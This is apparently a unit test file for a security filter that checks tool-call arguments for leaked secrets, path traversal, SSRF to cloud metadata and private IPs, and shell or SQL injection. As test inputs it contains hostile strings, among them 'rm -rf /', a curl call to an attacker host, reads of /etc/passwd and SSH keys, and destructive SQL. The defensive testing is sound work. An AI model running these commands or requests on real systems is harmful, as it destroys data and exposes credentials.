"""Unit tests for Zenith Autonomous Threat Shield (DLP, SSRF, Traversal, Injections)."""

import pytest
from zenith.core.evaluator import SafeASTEvaluator
from zenith.core.shields import (
    AutonomousThreatShield,
    contains_pii,
    is_ip_private_or_restricted,
    is_public_url,
    is_safe_path,
    luhn_verify,
    matches,
    normalize_text,
)


def test_normalization():
    """Verify multi-pass URL decoding and NFKC unicode normalization."""
    # Double-encoded traversal
    assert normalize_text("%252e%252e%252f") == "../"
    # Null byte stripping
    assert normalize_text("test\x00file.env") == "testfile.env"
    # Fullwidth unicode normalization
    assert normalize_text("ｈｅｌｌｏ") == "hello"


def test_luhn_credit_card_algorithm():
    """Verify Luhn algorithm validation for credit card numbers."""
    # Valid Visa test card number
    assert luhn_verify("4532015112830366") is True
    # Invalid card number
    assert luhn_verify("4532015112830367") is False
    # All repeated digits must not trigger false positives
    assert luhn_verify("0000000000000000") is False


def test_dlp_secret_detection():
    """Verify detection of various secret keys and credentials."""
    shield = AutonomousThreatShield()

    # AWS Key
    det = shield.inspect_arguments({"secret": "AKIAIOSFODNN7EXAMPLE"})
    assert det is not None and det.category == "DLP Exfiltration"

    # GitHub Token
    det = shield.inspect_arguments({"token": "ghp_1234567890abcdefghijklmnopqrstuvwxyz12"})
    assert det is not None and "GitHub" in det.description

    # OpenAI API Key
    det = shield.inspect_arguments({"key": "sk-proj-abcde1234567890abcdefghij"})
    assert det is not None and "OpenAI" in det.description

    # PEM Private Key
    det = shield.inspect_arguments({"pem": "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA..."})
    assert det is not None and "PEM" in det.description

    # Database URI with Password
    det = shield.inspect_arguments({"db": "postgresql://postgres:SuperSecretP@ssword@db.internal:5432/prod"})
    assert det is not None and "Database" in det.description

    # US SSN
    det = shield.inspect_arguments({"ssn": "123-45-6789"})
    assert det is not None and "Social Security" in det.description

    # Indian PAN
    det = shield.inspect_arguments({"pan": "ABCDE1234F"})
    assert det is not None and "PAN" in det.description

    # Safe data must pass
    assert shield.inspect_arguments({"user": "john_doe", "count": 42}) is None


def test_path_traversal_detection():
    """Verify path traversal sequences and sensitive file accesses are blocked."""
    shield = AutonomousThreatShield()

    assert shield.inspect_arguments({"path": "../../etc/passwd"}) is not None
    assert shield.inspect_arguments({"path": "folder/..\\..\\sensitive.txt"}) is not None
    assert shield.inspect_arguments({"path": "%2e%2e%2fconfig.json"}) is not None
    assert shield.inspect_arguments({"file": ".env"}) is not None
    assert shield.inspect_arguments({"file": ".ssh/id_rsa"}) is not None
    assert shield.inspect_arguments({"file": "system32/config/sam"}) is not None

    # Safe relative paths inside workspace
    assert shield.inspect_arguments({"path": "workspace/reports/summary.csv"}) is None


def test_ssrf_metadata_and_private_ip_detection():
    """Verify SSRF protection against cloud metadata and private IP endpoints."""
    shield = AutonomousThreatShield()

    # AWS/GCP Metadata
    assert shield.inspect_arguments({"url": "http://169.254.169.254/latest/meta-data/"}) is not None
    assert shield.inspect_arguments({"url": "http://metadata.google.internal/computeMetadata/v1/"}) is not None
    assert shield.inspect_arguments({"url": "http://100.100.100.200/latest/meta-data/"}) is not None

    # Loopback & Private IPs
    assert shield.inspect_arguments({"endpoint": "http://127.0.0.1:8080/admin"}) is not None
    assert shield.inspect_arguments({"endpoint": "http://localhost:5000/api"}) is not None
    assert shield.inspect_arguments({"endpoint": "http://10.0.0.5/api"}) is not None
    assert shield.inspect_arguments({"endpoint": "http://192.168.1.1/"}) is not None

    # Public safe URLs must pass
    assert shield.inspect_arguments({"url": "https://api.github.com/repos/google/gemini"}) is None


def test_command_and_sql_injection():
    """Verify shell chaining and destructive SQL operations are detected."""
    shield = AutonomousThreatShield()

    # Command Chaining
    assert shield.inspect_arguments({"cmd": "echo test; rm -rf /"}) is not None
    assert shield.inspect_arguments({"cmd": "build && curl http://attacker.com"}) is not None
    assert shield.inspect_arguments({"cmd": "echo `id`"}) is not None
    assert shield.inspect_arguments({"cmd": "echo $(whoami)"}) is not None

    # Destructive SQL
    assert shield.inspect_arguments({"query": "DROP TABLE users;"}) is not None
    assert shield.inspect_arguments({"query": "TRUNCATE TABLE logs;"}) is not None
    assert shield.inspect_arguments({"query": "SELECT * FROM data INTO OUTFILE '/tmp/dump.txt'"}) is not None

    # Standard safe command and query
    assert shield.inspect_arguments({"cmd": "git status"}) is None
    assert shield.inspect_arguments({"query": "SELECT id, name FROM customers WHERE active = 1;"}) is None


def test_evaluator_shield_helpers():
    """Verify safe AST evaluator can call shield helper functions in policy expressions."""
    evaluator = SafeASTEvaluator()
    scope = {
        "args": {
            "target_url": "https://api.stripe.com/v1/charges",
            "file_path": "documents/invoice.pdf",
            "text": "Call me at 555-1234",
            "pan": "ABCDE1234F",
        }
    }

    assert evaluator.evaluate("is_public_url(args.target_url)", scope) is True
    assert evaluator.evaluate("is_safe_path(args.file_path)", scope) is True
    assert evaluator.evaluate("contains_pii(args.pan)", scope) is True
    assert evaluator.evaluate("matches('^ABCDE', args.pan)", scope) is True
